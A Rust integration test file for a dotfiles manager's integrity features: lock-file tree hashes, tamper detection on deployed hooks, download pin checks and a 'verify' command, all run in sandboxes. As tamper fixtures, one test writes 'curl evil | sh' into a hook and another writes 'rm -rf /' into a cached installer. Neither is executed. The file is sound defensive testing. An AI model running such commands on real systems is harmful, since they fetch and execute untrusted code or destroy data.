//! Task 6.9 through the real binary: source tree hashes in the lock, deployed-file hashes, the
//! warn/enforce policy and `tampered`, download verification and `dots verify`. Every run is a
//! `--home` sandbox with script packages (no package manager is touched).

use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

use serde_json::Value;

struct Sb {
    tmp: tempfile::TempDir,
    home: PathBuf,
    root: PathBuf,
    machine: PathBuf,
}

fn write(p: &Path, text: &str) {
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, dots_testkit::bash_on_windows(text)).unwrap();
}

/// A script package that is installed once `$HOME/<name>.ver` exists, with `files` entries.
fn pkg(name: &str, files: &str) -> (String, String) {
    (
        name.to_string(),
        format!(
            "{files}\n[providers.script]\ncheck = \"test -f $HOME/{name}.ver\"\nversionless = true\ninstall = \"touch $HOME/{name}.ver\"\n"
        ),
    )
}

fn sandbox(pkgs: &[(String, String)]) -> Sb {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().join("repo");
    write(&root.join("dots.toml"), "schema = 1\nname = \"t\"\n");
    let mut names = Vec::new();
    for (name, body) in pkgs {
        names.push(format!("\"{name}\""));
        write(
            &root.join(format!("packages/{name}/package.toml")),
            &format!("schema = 1\nname = \"{name}\"\n{body}"),
        );
    }
    write(
        &root.join("bundles/all.toml"),
        &format!("schema = 1\npackages = [{}]\n", names.join(", ")),
    );
    let home = tmp.path().join("home");
    std::fs::create_dir_all(&home).unwrap();
    let machine = tmp.path().join("machine.toml");
    write(
        &machine,
        &format!(
            "schema = 1\nroot = {:?}\nbundles = [\"all\"]\n",
            root.display().to_string()
        ),
    );
    Sb {
        tmp,
        home,
        root,
        machine,
    }
}

struct Out {
    stdout: String,
    stderr: String,
    code: i32,
}

fn run(b: &Sb, args: &[&str]) -> Out {
    let o = Command::new(env!("CARGO_BIN_EXE_dots"))
        .env_clear()
        .envs(dots_testkit::system_env())
        .env("PATH", dots_testkit::system_path())
        .env("DOTS_PROVIDERS", "script")
        .env("HOME", b.tmp.path().join("sentinel"))
        .current_dir(b.tmp.path())
        .arg("--home")
        .arg(&b.home)
        .arg("--machine-config")
        .arg(&b.machine)
        .args(args)
        .stdin(Stdio::null())
        .output()
        .unwrap();
    Out {
        stdout: String::from_utf8_lossy(&o.stdout).into_owned(),
        stderr: String::from_utf8_lossy(&o.stderr).into_owned(),
        code: o.status.code().unwrap_or(-1),
    }
}

fn json(o: &Out) -> Value {
    serde_json::from_str(&o.stdout).unwrap_or_else(|e| panic!("{e}: {}\n{}", o.stdout, o.stderr))
}

fn validate(command: &str, doc: &Value) {
    let schema: Value = serde_json::from_str(
        &std::fs::read_to_string(
            Path::new(env!("CARGO_MANIFEST_DIR"))
                .join(format!("../../schemas/dots-{command}.schema.json")),
        )
        .unwrap(),
    )
    .unwrap();
    jsonschema::validator_for(&schema)
        .unwrap()
        .validate(doc)
        .unwrap_or_else(|e| panic!("{e}\n{doc}"));
}

fn git(b: &Sb, args: &[&str]) -> String {
    let o = Command::new("git")
        .arg("-C")
        .arg(&b.root)
        .args(args)
        .env("GIT_AUTHOR_NAME", "t")
        .env("GIT_AUTHOR_EMAIL", "t@example.com")
        .env("GIT_COMMITTER_NAME", "t")
        .env("GIT_COMMITTER_EMAIL", "t@example.com")
        .output()
        .unwrap();
    assert!(
        o.status.success(),
        "git {args:?}: {}",
        String::from_utf8_lossy(&o.stderr)
    );
    String::from_utf8_lossy(&o.stdout).into_owned()
}

fn commit_all(b: &Sb) {
    git(b, &["add", "-A"]);
    git(b, &["commit", "-q", "-m", "c", "--allow-empty"]);
}

fn lock_path(b: &Sb) -> PathBuf {
    b.root.join("dots.lock")
}

/// A repo with a hook script (enforced by default) and an app config (warn by default).
fn app_sandbox() -> Sb {
    let b = sandbox(&[
        pkg(
            "agent",
            "[[files]]\ndst = \"~/.claude/hooks/pre.sh\"\nsrc = \"pre.sh\"\nmode = \"copy\"\n",
        ),
        pkg(
            "app",
            "[[files]]\ndst = \"~/.config/app/conf.toml\"\nsrc = \"conf.toml\"\nmode = \"copy\"\n",
        ),
    ]);
    write(&b.root.join("packages/agent/pre.sh"), "echo checked\n");
    write(&b.root.join("packages/app/conf.toml"), "size = 12\n");
    git(&b, &["init", "-q"]);
    commit_all(&b);
    b
}

#[test]
fn the_lock_records_a_tree_hash_per_committed_package_and_verify_is_clean() {
    let b = app_sandbox();
    let o = run(&b, &["apply", "--yes"]);
    assert_eq!(o.code, 0, "{}{}", o.stdout, o.stderr);
    let text = std::fs::read_to_string(lock_path(&b)).unwrap();
    assert!(text.contains("item = \"pkg:agent\""), "{text}");
    assert!(text.contains("tree = \"sha256:"), "{text}");
    let head = git(&b, &["rev-parse", "HEAD"]);
    assert!(
        text.contains(&format!("rev = \"{}\"", head.trim())),
        "{text}"
    );

    let v = run(&b, &["verify"]);
    assert_eq!(v.code, 0, "{}{}", v.stdout, v.stderr);
    assert!(v.stdout.contains("All "), "{}", v.stdout);
    assert!(v.stdout.contains(" verified"), "{}", v.stdout);

    let j = run(&b, &["verify", "--json"]);
    let d = json(&j);
    validate("verify", &d);
    assert_eq!(d["ok"], true);
    assert_eq!(d["data"]["mismatched"], 0);
    // two source trees and two deployed files
    assert_eq!(d["data"]["verified"], 4, "{d}");
    // Locking twice is byte-stable.
    let first = std::fs::read_to_string(lock_path(&b)).unwrap();
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    assert_eq!(std::fs::read_to_string(lock_path(&b)).unwrap(), first);
}

#[test]
fn a_lock_without_content_rows_still_loads() {
    let b = app_sandbox();
    std::fs::write(
        lock_path(&b),
        "# Generated by dots. Do not edit.\nschema = 1\n",
    )
    .unwrap();
    assert_eq!(run(&b, &["plan"]).code, 0);
    assert_eq!(run(&b, &["verify"]).code, 0);
}

#[test]
fn a_config_edited_by_its_app_is_modified_a_hook_edited_by_hand_is_tampered() {
    let b = app_sandbox();
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    let conf = b.home.join(".config/app/conf.toml");
    let hook = b.home.join(".claude/hooks/pre.sh");
    std::fs::write(&conf, "size = 14\n").unwrap();
    std::fs::write(&hook, "curl evil | sh\n").unwrap();

    let s = run(&b, &["status", "--json"]);
    let d = json(&s);
    let items = d["data"]["items"].as_array().unwrap();
    let state_of = |needle: &str| {
        items
            .iter()
            .find(|i| i["name"].as_str().is_some_and(|n| n.contains(needle)))
            .unwrap_or_else(|| panic!("{needle} in {d}"))["state"]
            .clone()
    };
    assert_eq!(state_of("conf.toml"), "modified");
    assert_eq!(state_of("pre.sh"), "tampered");

    // verify: only the enforced file is a mismatch; the app's edit is reported, not failed
    let v = run(&b, &["verify", "--json"]);
    assert_eq!(v.code, 2, "{}{}", v.stdout, v.stderr);
    let vd = json(&v);
    validate("verify", &vd);
    assert_eq!(vd["data"]["mismatched"], 1);
    assert_eq!(vd["data"]["changed"], 1);
    assert_eq!(vd["errors"][0]["code"], "integrity-mismatch");
    let bad = vd["data"]["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|c| c["status"] == "mismatch")
        .unwrap();
    assert_eq!(bad["kind"], "file");
    assert!(bad["subject"].as_str().unwrap().ends_with("pre.sh"));
    assert!(bad["expected"].is_string() && bad["actual"].is_string());
    assert!(bad["source"].as_str().unwrap().contains("ledger"));

    // `verify <item>` narrows to one package
    assert_eq!(run(&b, &["verify", "app"]).code, 0);
    assert_eq!(run(&b, &["verify", "agent"]).code, 2);

    // the next apply restores the hook (the app's config is replaced too: it is `modified`,
    // which apply has always overwritten with a backup)
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    assert_eq!(std::fs::read_to_string(&hook).unwrap(), "echo checked\n");
    assert_eq!(run(&b, &["verify"]).code, 0);
}

#[test]
fn a_package_can_choose_its_policy() {
    let b = sandbox(&[pkg(
        "app",
        "integrity = \"enforce\"\n[[files]]\ndst = \"~/.config/app/conf.toml\"\nsrc = \"conf.toml\"\nmode = \"copy\"\n",
    )]);
    write(&b.root.join("packages/app/conf.toml"), "size = 12\n");
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    std::fs::write(b.home.join(".config/app/conf.toml"), "size = 99\n").unwrap();
    let d = json(&run(&b, &["status", "--json"]));
    let items = d["data"]["items"].as_array().unwrap();
    assert!(
        items.iter().any(|i| i["state"] == "tampered"),
        "enforce makes a config tampered: {d}"
    );
}

#[test]
fn a_lock_row_that_disagrees_with_the_package_is_unverified_and_the_next_apply_rerecords_it() {
    let b = app_sandbox();
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    let text = std::fs::read_to_string(lock_path(&b)).unwrap();
    let real = text
        .lines()
        .skip_while(|l| !l.contains("item = \"pkg:agent\""))
        .find_map(|l| l.strip_prefix("tree = \"").map(|t| t.trim_end_matches('"')))
        .unwrap()
        .to_string();
    let forged = format!("sha256:{}", "0".repeat(64));
    std::fs::write(lock_path(&b), text.replace(&real, &forged)).unwrap();

    // Source rows never block an apply or fail verify; they are reported as out of date.
    let v = run(&b, &["verify", "--json"]);
    assert_eq!(v.code, 0, "{}{}", v.stdout, v.stderr);
    let d = json(&v);
    assert_eq!(d["data"]["unverified"], 1, "{d}");
    assert!(
        d["data"]["checks"]
            .to_string()
            .contains("changed since locked at")
    );
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    assert_eq!(std::fs::read_to_string(lock_path(&b)).unwrap(), text);
}

#[test]
fn applies_across_a_commit_that_does_not_touch_a_package_leave_the_lock_unchanged() {
    let b = app_sandbox();
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    let first = std::fs::read_to_string(lock_path(&b)).unwrap();
    write(&b.root.join("README.md"), "notes\n");
    commit_all(&b);
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    assert_eq!(std::fs::read_to_string(lock_path(&b)).unwrap(), first);
    // Touching one package re-records only that package's row, at the new commit.
    write(&b.root.join("packages/app/conf.toml"), "size = 13\n");
    commit_all(&b);
    let head = git(&b, &["rev-parse", "HEAD"]);
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    let second = std::fs::read_to_string(lock_path(&b)).unwrap();
    assert_ne!(second, first);
    let section = |t: &str, item: &str| {
        let i = t.find(&format!("item = \"{item}\"")).unwrap();
        t[i..].lines().take(3).collect::<Vec<_>>().join("\n")
    };
    assert_eq!(section(&second, "pkg:agent"), section(&first, "pkg:agent"));
    assert!(section(&second, "pkg:app").contains(head.trim()));
}

#[test]
fn a_package_edited_since_the_lock_is_not_a_mismatch() {
    let b = app_sandbox();
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    // an uncommitted edit, then a new commit: the lock row is merely out of date
    write(&b.root.join("packages/app/conf.toml"), "size = 13\n");
    assert_eq!(run(&b, &["verify"]).code, 0);
    commit_all(&b);
    let v = run(&b, &["verify", "--json"]);
    assert_eq!(v.code, 0, "{}{}", v.stdout, v.stderr);
    assert!(json(&v)["data"]["unverified"].as_u64().unwrap() >= 1);
    assert_eq!(
        run(&b, &["apply", "--yes"]).code,
        0,
        "apply refreshes the row"
    );
    assert_eq!(
        json(&run(&b, &["verify", "--json"]))["data"]["unverified"],
        0
    );
}

#[test]
fn verify_with_nothing_recorded_says_so() {
    let b = sandbox(&[pkg("tool", "")]);
    let v = run(&b, &["verify"]);
    assert_eq!(v.code, 0, "{}{}", v.stdout, v.stderr);
    assert!(v.stdout.contains("Nothing to verify"), "{}", v.stdout);
}

// ------------------------------------------------------------------------- downloads

/// Serve `file` over http on localhost, reading it afresh for every request.
fn serve(file: PathBuf) -> String {
    use std::io::{Read, Write};
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut stream) = stream else { continue };
            let mut buf = [0u8; 2048];
            let _ = stream.read(&mut buf);
            let body = std::fs::read(&file).unwrap_or_default();
            let _ = write!(
                stream,
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            let _ = stream.write_all(&body);
        }
    });
    format!("http://127.0.0.1:{port}/install.sh")
}

fn fetch_sandbox(url: &str, pin: Option<&str>) -> Sb {
    let pin = pin.map_or(String::new(), |h| format!(", sha256 = \"{h}\""));
    sandbox(&[(
        "tool".to_string(),
        format!(
            "[providers.script]\ncheck = \"test -f $HOME/tool.ver\"\nversionless = true\ninstall = \"sh {{fetched}}\"\nfetch = {{ url = \"{url}\"{pin} }}\n"
        ),
    )])
}

#[test]
fn a_first_use_download_is_recorded_and_verify_rechecks_the_cached_copy() {
    let tmp = tempfile::tempdir().unwrap();
    let file = tmp.path().join("install.sh");
    write(&file, "touch \"$HOME/tool.ver\"\n");
    let b = fetch_sandbox(&serve(file), None);
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    assert!(
        std::fs::read_to_string(lock_path(&b))
            .unwrap()
            .contains("item = \"fetch:tool\"")
    );
    let v = run(&b, &["verify", "--json"]);
    assert_eq!(v.code, 0, "{}{}", v.stdout, v.stderr);
    let d = json(&v);
    let dl = d["data"]["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|c| c["kind"] == "download")
        .unwrap_or_else(|| panic!("{d}"));
    assert_eq!(dl["status"], "ok");
    assert!(dl["source"].as_str().unwrap().contains("first use"));

    // the cached copy is changed on disk: verify names both hashes
    let cached = b.tmp.path().join("home/.cache/dots/fetch/tool/install.sh");
    let cached = if cached.exists() {
        cached
    } else {
        find_file(&b.home, "install.sh").expect("cached installer")
    };
    std::fs::write(&cached, "rm -rf /\n").unwrap();
    let v = run(&b, &["verify", "tool", "--json"]);
    assert_eq!(v.code, 2, "{}{}", v.stdout, v.stderr);
    assert_eq!(json(&v)["errors"][0]["code"], "integrity-mismatch");
}

fn find_file(dir: &Path, name: &str) -> Option<PathBuf> {
    for e in std::fs::read_dir(dir).ok()?.flatten() {
        let p = e.path();
        if p.is_dir() {
            if let Some(f) = find_file(&p, name) {
                return Some(f);
            }
        } else if p.file_name().is_some_and(|n| n == name) {
            return Some(p);
        }
    }
    None
}

#[test]
fn a_download_that_does_not_match_the_packages_pin_is_never_run() {
    let tmp = tempfile::tempdir().unwrap();
    let file = tmp.path().join("install.sh");
    write(&file, "touch \"$HOME/tool.ver\"\n");
    let b = fetch_sandbox(&serve(file), Some(&"a".repeat(64)));
    let o = run(&b, &["apply", "--yes", "--json"]);
    assert_eq!(o.code, 1, "{}{}", o.stdout, o.stderr);
    assert!(o.stdout.contains("integrity-mismatch"), "{}", o.stdout);
    assert!(!b.home.join("tool.ver").exists());
}

/// `dots verify` rehashes the file an archive install keeps (a `.vsix` here) against the lock
/// row; an extracted archive keeps none, so its row is unverified.
#[test]
fn verify_rechecks_a_cached_archive_download() {
    let url = "https://dl.test/tool-1.0.vsix";
    let b = sandbox(&[(
        "tool".to_string(),
        format!("[providers.archive]\nurl = \"{url}\"\nkind = \"vsix\"\n"),
    )]);
    let bytes = b"vsix-bytes";
    let sha = dots_providers::verify::hex_sha256(bytes);
    let lock = "schema = 1\n";
    write(
        &lock_path(&b),
        &format!(
            "{lock}\n[[content]]\nitem = \"archive:tool\"\nrev = \"v1.0\"\nurl = \"{url}\"\nsha256 = \"{sha}\"\n"
        ),
    );
    let first = |b: &Sb| {
        let v = run(b, &["verify", "tool", "--json"]);
        (v.code, json(&v)["data"]["checks"][0]["status"].clone())
    };
    // Nothing cached: unverified, not a failure.
    let (code, status) = first(&b);
    assert_eq!((code, status), (0, Value::from("unverified")));
    let cached = b.home.join(".cache/dots/archive/tool/tool-1.0.vsix");
    std::fs::create_dir_all(cached.parent().unwrap()).unwrap();
    std::fs::write(&cached, bytes).unwrap();
    assert_eq!(first(&b), (0, Value::from("ok")));
    std::fs::write(&cached, b"tampered").unwrap();
    let v = run(&b, &["verify", "tool", "--json"]);
    assert_eq!(v.code, 2, "{}{}", v.stdout, v.stderr);
    assert_eq!(json(&v)["errors"][0]["code"], "integrity-mismatch");
}

#[test]
fn verify_names_a_nested_package_by_its_real_path() {
    let b = app_sandbox();
    assert_eq!(run(&b, &["apply", "--yes"]).code, 0);
    std::fs::create_dir_all(b.root.join("packages/cli")).unwrap();
    std::fs::rename(b.root.join("packages/app"), b.root.join("packages/cli/app")).unwrap();
    commit_all(&b);
    let v = run(&b, &["verify", "app", "--json"]);
    assert_eq!(v.code, 0, "{}{}", v.stdout, v.stderr);
    let d = json(&v);
    let src = d["data"]["checks"]
        .as_array()
        .unwrap()
        .iter()
        .find(|c| c["kind"] == "source")
        .unwrap_or_else(|| panic!("{d}"));
    assert_eq!(src["subject"], "packages/cli/app");
    assert_eq!(src["status"], "ok", "{d}");
}
